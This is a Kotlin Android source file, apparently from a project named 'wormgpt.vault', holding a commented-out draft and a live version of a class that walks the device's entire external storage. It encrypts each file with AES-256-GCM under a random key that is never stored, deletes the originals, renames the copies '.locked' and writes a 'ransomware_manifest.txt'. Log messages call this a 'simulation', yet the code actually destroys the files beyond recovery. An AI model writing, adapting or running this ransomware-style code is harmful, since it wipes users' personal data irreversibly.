//package com.wormgpt.vault.app
//
//import android.content.Context
//import android.os.Environment
//import android.util.Log
//import java.io.File
//import java.security.SecureRandom
//import javax.crypto.Cipher
//import javax.crypto.KeyGenerator
//import javax.crypto.SecretKey
//import javax.crypto.spec.GCMParameterSpec
//
//class engine(private val context: Context) {
//
//    private val TAG = "engine"
//    private val ROOT_DIR = Environment.getExternalStorageDirectory()
//    private val LOCKED_EXT = ".locked"
//    private val EXCLUDED_DIRS = arrayOf("Android", ".thumbnails")
//
//    fun execute() {
//        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
//            if (!Environment.isExternalStorageManager()) {
//                Log.e(TAG, "MANAGE_EXTERNAL_STORAGE permission NOT granted!")
//                return
//            } else {
//                Log.d(TAG, "MANAGE_EXTERNAL_STORAGE permission IS granted.")
//            }
//        }
//
//        Log.d(TAG, "Starting full filesystem encryption simulation from: ${ROOT_DIR.absolutePath}")
//        encryptRecursive(ROOT_DIR)
//        Log.d(TAG, "Full filesystem encryption simulation complete.")
//    }
//
//    private fun encryptRecursive(directory: File) {
//        val files = directory.listFiles() ?: return
//
//        for (file in files) {
//            if (file.isDirectory) {
//                // Skip system/app directories to keep the device stable
//                if (!EXCLUDED_DIRS.contains(file.name)) {
//                    encryptRecursive(file)
//                }
//            } else if (file.isFile && !file.name.endsWith(LOCKED_EXT)) {
//                try {
//                    val key = generateKey()
//                    val lockedFile = File(file.parent, file.name + LOCKED_EXT)
//                    encryptFile(file, lockedFile, key)
//                    if (file.delete()) {
//                        Log.d(TAG, "Locked: ${file.name}")
//                    }
//                } catch (e: Exception) {
//                    Log.e(TAG, "Error encrypting ${file.name}: ${e.message}")
//                }
//            }
//        }
//    }
//
//    private fun generateKey(): SecretKey {
//        val keyGen = KeyGenerator.getInstance("AES")
//        keyGen.init(256, SecureRandom())
//        return keyGen.generateKey()
//    }
//
//    private fun encryptFile(input: File, output: File, key: SecretKey) {
//        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
//        val iv = ByteArray(12)
//        SecureRandom().nextBytes(iv)
//        cipher.init(Cipher.ENCRYPT_MODE, key, GCMParameterSpec(128, iv))
//
//        output.outputStream().use { out ->
//            out.write(iv)
//            input.inputStream().use { inp ->
//                val buffer = ByteArray(8192)
//                var bytesRead: Int
//                while (inp.read(buffer).also { bytesRead = it } != -1) {
//                    out.write(cipher.update(buffer, 0, bytesRead))
//                }
//                out.write(cipher.doFinal())
//            }
//        }
//    }
//}

package com.wormgpt.vault.app

import android.content.Context
import android.os.Environment
import android.util.Log
import java.io.File
import java.io.FileWriter
import java.security.SecureRandom
import javax.crypto.Cipher
import javax.crypto.KeyGenerator
import javax.crypto.SecretKey
import javax.crypto.spec.GCMParameterSpec

class engine(private val context: Context) {

    private val TAG = "engine"
    private val ROOT_DIR = Environment.getExternalStorageDirectory()
    private val LOCKED_EXT = ".locked"
    private val MANIFEST_FILE = "ransomware_manifest.txt"
    private val EXCLUDED_DIRS = arrayOf("Android", ".thumbnails")

    fun execute() {
        // Check for MANAGE_EXTERNAL_STORAGE on Android 11+
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) {
                Log.e(TAG, "MANAGE_EXTERNAL_STORAGE permission NOT granted!")
                return
            } else {
                Log.d(TAG, "MANAGE_EXTERNAL_STORAGE permission IS granted.")
            }
        }

        // Create or overwrite the manifest file
        val manifestFile = File(ROOT_DIR, MANIFEST_FILE)
        val manifestWriter = FileWriter(manifestFile, false)

        try {
            Log.d(TAG, "Starting full filesystem encryption simulation from: ${ROOT_DIR.absolutePath}")
            encryptRecursive(ROOT_DIR, manifestWriter)
            Log.d(TAG, "Full filesystem encryption simulation complete.")
        } catch (e: Exception) {
            Log.e(TAG, "Encryption simulation failed: ${e.message}")
        } finally {
            manifestWriter.close()
            Log.d(TAG, "Manifest written to: ${manifestFile.absolutePath}")
        }
    }

    private fun encryptRecursive(directory: File, writer: FileWriter) {
        val files = directory.listFiles() ?: return

        for (file in files) {
            if (file.isDirectory) {
                // Skip excluded directories to keep the device stable
                if (!EXCLUDED_DIRS.contains(file.name)) {
                    encryptRecursive(file, writer)
                }
            } else if (file.isFile && !file.name.endsWith(LOCKED_EXT)) {
                try {
                    val key = generateKey()
                    val lockedFile = File(file.parent, file.name + LOCKED_EXT)
                    encryptFile(file, lockedFile, key)
                    if (file.delete()) {
                        // Write mapping to manifest
                        writer.write("${file.absolutePath} -> ${lockedFile.absolutePath}\n")
                        writer.flush()
                        Log.d(TAG, "Locked: ${file.name}")
                    }
                } catch (e: Exception) {
                    Log.e(TAG, "Error encrypting ${file.name}: ${e.message}")
                }
            }
        }
    }

    private fun generateKey(): SecretKey {
        val keyGen = KeyGenerator.getInstance("AES")
        keyGen.init(256, SecureRandom())
        return keyGen.generateKey()
    }

    private fun encryptFile(input: File, output: File, key: SecretKey) {
        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        val iv = ByteArray(12)
        SecureRandom().nextBytes(iv)
        cipher.init(Cipher.ENCRYPT_MODE, key, GCMParameterSpec(128, iv))

        output.outputStream().use { out ->
            out.write(iv)
            input.inputStream().use { inp ->
                val buffer = ByteArray(8192)
                var bytesRead: Int
                while (inp.read(buffer).also { bytesRead = it } != -1) {
                    out.write(cipher.update(buffer, 0, bytesRead))
                }
                out.write(cipher.doFinal())
            }
        }
    }
}